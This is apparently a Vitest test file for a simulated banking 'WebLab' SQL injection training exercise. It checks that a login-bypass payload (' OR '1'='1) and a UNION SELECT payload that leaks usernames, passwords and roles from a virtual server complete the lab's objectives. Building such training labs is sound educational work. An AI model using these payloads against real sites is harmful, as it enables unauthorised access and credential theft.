import { describe, expect, it } from 'vitest'
import { VirtualServer } from '../engine'
import { completedObjectiveIds } from '../objectives'
import bancoRaw from '../fixtures/banco-sqli.json'
import type { TranscriptEntry, VirtualRequest, WebLabSpec } from '../types'

const spec = bancoRaw as unknown as WebLabSpec
const UNION = '0\' UNION SELECT username,password,role FROM users-- -'

// Dirige uma sequencia de requisicoes pelo mesmo servidor (cookie jar
// compartilhado) e devolve o historico no formato que objectives.ts consome.
function drive(reqs: VirtualRequest[]): TranscriptEntry[] {
  const server = new VirtualServer(spec)
  const history: TranscriptEntry[] = []
  reqs.forEach((req, i) => {
    const res = server.handle(req)
    history.push({
      id: `req-${i}`,
      method: req.method,
      path: req.path,
      status: res.status,
      request_body: req.body,
      response_headers: res.headers,
      response_body: res.body,
      timestamp: i
    })
  })
  return history
}

describe('banco-sqli WebLab', () => {
  it('bypass de login por SQLi segue o redirect e conclui o objetivo', () => {
    const history = drive([
      { method: 'POST', path: '/login', body: { username: 'qualquer', password: '\' OR \'1\'=\'1' } }
    ])
    expect(history[0]?.status).toBe(200)
    expect(history[0]?.response_body).toContain('Painel administrativo')
    expect(completedObjectiveIds(spec.objectives, history).has('sqli-login-bypass')).toBe(true)
  })

  it('extracao por UNION vaza as credenciais e conclui o objetivo', () => {
    const history = drive([
      { method: 'POST', path: '/login', body: { username: 'qualquer', password: '\' OR \'1\'=\'1' } },
      { method: 'GET', path: `/consulta?conta=${UNION}` }
    ])
    expect(history[1]?.status).toBe(200)
    expect(history[1]?.response_body).toContain('C0fr3-F0rt3!2024')
    expect(completedObjectiveIds(spec.objectives, history).has('sqli-union-extract')).toBe(true)
  })

  it('login valido autentica e a busca normal nao vaza credenciais', () => {
    const history = drive([
      { method: 'POST', path: '/login', body: { username: 'joao', password: 'joao123' } },
      { method: 'GET', path: '/consulta?conta=0001' }
    ])
    expect(history[0]?.response_body).toContain('Painel administrativo')
    expect(history[1]?.response_body).toContain('Ana Paula')
    expect(history[1]?.response_body).not.toContain('C0fr3-F0rt3!2024')
  })

  it('credenciais invalidas sao rejeitadas', () => {
    const history = drive([
      { method: 'POST', path: '/login', body: { username: 'joao', password: 'errado' } }
    ])
    expect(history[0]?.status).toBe(401)
    expect(completedObjectiveIds(spec.objectives, history).size).toBe(0)
  })
})
